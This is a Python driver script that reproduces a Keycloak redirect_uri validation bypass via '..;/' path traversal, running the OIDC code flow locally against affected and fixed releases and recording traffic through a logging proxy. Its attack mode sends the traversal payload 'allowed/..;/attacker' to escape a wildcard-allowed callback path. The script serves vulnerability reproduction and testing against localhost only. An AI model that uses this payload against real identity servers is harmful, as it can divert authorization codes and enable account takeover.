"""Authorization-code flow against a Keycloak authorization server (GHSA-cjm2-j6cm-6p6m / CVE-2026-3872,
redirect_uri validation bypass via ..;/ path traversal), recorded by the MSC Logger.
Usage: python3 driver.py RELEASE PORT MODE N
  RELEASE: label (affected-26.5.6 / fixed-26.5.7); PORT: host port of that Keycloak;
  MODE: conforming (redirect_uri is the registered callback) or attack (redirect_uri uses ..;/ to escape the
        wildcard-allowed path); N: run number. Env: KC_ADMIN_PW (admin password, generated at start, never written).
The realm msc-rs-runkc, a public client with a WILDCARD redirect URI (http://localhost:APP/allowed/*) and a user are
created on first use; the user's password is generated per process. A catch-all server on APP absorbs the callback.
Writes runs/<RELEASE>-<MODE>-<N>/{config.json,events.jsonl,driver-summary.json}. No code/token/password is written
(the Logger redacts them)."""
import html, http.cookiejar, http.server, json, os, re, secrets, socketserver, subprocess, sys, threading, time
import urllib.error, urllib.parse, urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, '..', '..', '..', '..', '..'))
JAR = os.path.join(ROOT, 'frontend', 'msc-logger-2', 'msc-logger-2.jar')
JAVA = os.path.join(subprocess.run(['/usr/libexec/java_home'], capture_output=True, text=True).stdout.strip(), 'bin', 'java')
REALM, UA_PORT, APP_PORT = 'msc-rs-runkc', 11810, 11820
APP = 'http://localhost:%d' % APP_PORT
CALLBACK = APP + '/allowed/cb'                       # registered concrete callback (under the wildcard)
release, port, mode, n = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
BASE = 'http://localhost:%d' % port
OIDC = '/realms/%s/protocol/openid-connect' % REALM


def call(url, data=None, headers=None, opener=None, method=None):
    rq = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data,
                                headers=headers or {}, method=method)
    try:
        r = (opener or urllib.request.build_opener(urllib.request.ProxyHandler({}))).open(rq, timeout=30)
        return r.status, r.read().decode('utf-8', 'replace'), r.geturl()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace'), url


def admin(path, body=None, method=None):
    st, txt, _ = call(BASE + '/realms/master/protocol/openid-connect/token',
                      {'grant_type': 'password', 'client_id': 'admin-cli', 'username': 'admin', 'password': os.environ['KC_ADMIN_PW']})
    tok = json.loads(txt)['access_token']
    return call(BASE + '/admin/realms' + path, json.dumps(body).encode() if body is not None else None,
                {'Authorization': 'Bearer ' + tok, 'Content-Type': 'application/json'}, method=method)


def setup(user_pw):
    if admin('/' + REALM)[0] != 200:
        admin('', {'realm': REALM, 'enabled': True})
        admin('/%s/clients' % REALM, {'clientId': 'web', 'publicClient': True, 'standardFlowEnabled': True,
                                      'directAccessGrantsEnabled': False,
                                      'redirectUris': [APP + '/allowed/*'], 'webOrigins': ['+'],
                                      'attributes': {'pkce.code.challenge.method': ''}})
        admin('/%s/users' % REALM, {'username': 'rs-tester', 'enabled': True, 'emailVerified': True,
                                    'email': 'rs-tester@example.org', 'firstName': 'Rs', 'lastName': 'Tester'})
    uid = json.loads(admin('/%s/users?username=rs-tester' % REALM)[1])[0]['id']
    admin('/%s/users/%s/reset-password' % (REALM, uid), {'type': 'password', 'value': user_pw, 'temporary': False}, method='PUT')


def config():
    return {
        'protocol': 'OIDC', 'sessionId': 'runkc-cjm2', 'webapp': '', 'eventLog': 'events.jsonl', 'keepAnomalous': True,
        'defaultSource': 'User-Agent', 'listeners': {str(UA_PORT): 'User-Agent'},
        'endpoints': [{'actor': 'AS', 'host': 'localhost:%d' % port, 'path': '/realms/%s/*' % REALM}],
        'labels': [
            {'label': 'AuthRequest', 'generic': 'Request', 'path': OIDC + '/auth',
             'mandatoryParams': ['response_type', 'client_id', 'redirect_uri']},
            # the code-carrying redirect of the Keycloak code flow is the 302 from login-actions/authenticate, not the
            # 200 login page returned by /auth; label that redirect as the AuthResponse (T2) of reference-oidc-idp-authz
            {'label': 'AuthResponse', 'generic': 'Response',
             'path': '/realms/%s/login-actions/authenticate' % REALM, 'requiredParams': []}],
        'metadata': ['response_type', 'client_id', 'redirect_uri', 'scope', 'state', 'code', 'error', 'error_description', 'Location'],
        'redact': ['code', 'access_token', 'id_token', 'refresh_token', 'client_secret', 'password',
                   'code_verifier', 'session_code', 'tab_id', 'execution', 'client_assertion'],
    }


class Lax(http.cookiejar.DefaultCookiePolicy):
    # local HTTP test: Keycloak sets its session cookies with SameSite=None; Secure, which a browser would send over
    # localhost but urllib would not over plain HTTP; accept them so the scripted login carries KC_RESTART etc.
    def return_ok_secure(self, cookie, request):
        return True


def via(proxy_port, jar=None):
    hs = [urllib.request.ProxyHandler({'http': 'http://127.0.0.1:%d' % proxy_port})]
    if jar is not None:
        hs.append(urllib.request.HTTPCookieProcessor(jar))
    return urllib.request.build_opener(*hs)


def form(page):
    m = re.search(r'<form[^>]*action="([^"]+)"[^>]*>(.*?)</form>', page, re.S | re.I)
    if not m:
        return None, {}
    fields = {}
    for i in re.findall(r'<input\b[^>]*>', m.group(2), re.I):
        nm, val, typ = re.search(r'\bname="([^"]*)"', i), re.search(r'\bvalue="([^"]*)"', i), re.search(r'\btype="([^"]*)"', i)
        if nm:
            fields[nm.group(1)] = (html.unescape(val.group(1)) if val else '', typ.group(1).lower() if typ else 'text')
    return html.unescape(m.group(1)), fields


class Catch(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.send_header('Content-Type', 'text/plain'); self.end_headers()
        self.wfile.write(b'ok')
    def log_message(self, *a):
        pass


class Server(socketserver.TCPServer):
    allow_reuse_address = True


def main():
    user_pw = secrets.token_urlsafe(18)
    setup(user_pw)
    run = os.path.join(HERE, 'runs', '%s-%s-%s' % (release, mode, n))
    os.makedirs(run, exist_ok=True)
    if os.path.exists(os.path.join(run, 'events.jsonl')):
        raise SystemExit('run directory already holds a capture: ' + run)
    json.dump(config(), open(os.path.join(run, 'config.json'), 'w'), indent=1)
    httpd = Server(('127.0.0.1', APP_PORT), Catch)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    proxy = subprocess.Popen([JAVA, '-cp', JAR, 'eu.fbk.msclogger.StandaloneProxy', 'config.json'], cwd=run,
                             stdout=open(os.path.join(run, 'proxy.log'), 'w'), stderr=subprocess.STDOUT)
    summary = {'release': release, 'mode': mode, 'steps': []}
    try:
        time.sleep(2.0)
        browser = via(UA_PORT, http.cookiejar.CookieJar(policy=Lax()))
        redirect_uri = CALLBACK if mode == 'conforming' else APP + '/allowed/..;/attacker'
        state = secrets.token_urlsafe(12)
        q = urllib.parse.urlencode({'response_type': 'code', 'client_id': 'web', 'redirect_uri': redirect_uri,
                                    'scope': 'openid', 'state': state})
        st, page, url = call(BASE + OIDC + '/auth?' + q, opener=browser)
        summary['steps'].append({'step': 'authorization request', 'status': st, 'redirect_uri': redirect_uri,
                                 'landed': urllib.parse.urlparse(url).path})
        for _ in range(6):
            action, fields = form(page)
            if action is None:
                break
            data = {}
            for k, (v, typ) in fields.items():
                if k == 'username':
                    data[k] = 'rs-tester'
                elif k == 'password':
                    data[k] = user_pw
                elif k == 'cancel' or (typ == 'submit' and k not in ('accept', 'login')):
                    continue
                else:
                    data[k] = v
            kind = 'login form' if 'password' in fields else 'consent form' if 'accept' in fields else 'form'
            st, page, url = call(urllib.parse.urljoin(url, action), data, opener=browser)
            summary['steps'].append({'step': 'browser: %s' % kind, 'status': st, 'landed': urllib.parse.urlparse(url).path,
                                     'host': urllib.parse.urlparse(url).netloc})
        summary['final_url_path'] = urllib.parse.urlparse(url).path
        summary['reached_app'] = urllib.parse.urlparse(url).netloc == ('localhost:%d' % APP_PORT)
        time.sleep(1.0)
    finally:
        proxy.terminate(); proxy.wait(timeout=10); httpd.shutdown()
    json.dump(summary, open(os.path.join(run, 'driver-summary.json'), 'w'), indent=1)
    print(release, mode, n, '| reached_app', summary.get('reached_app'), '| final', summary.get('final_url_path'))


main()
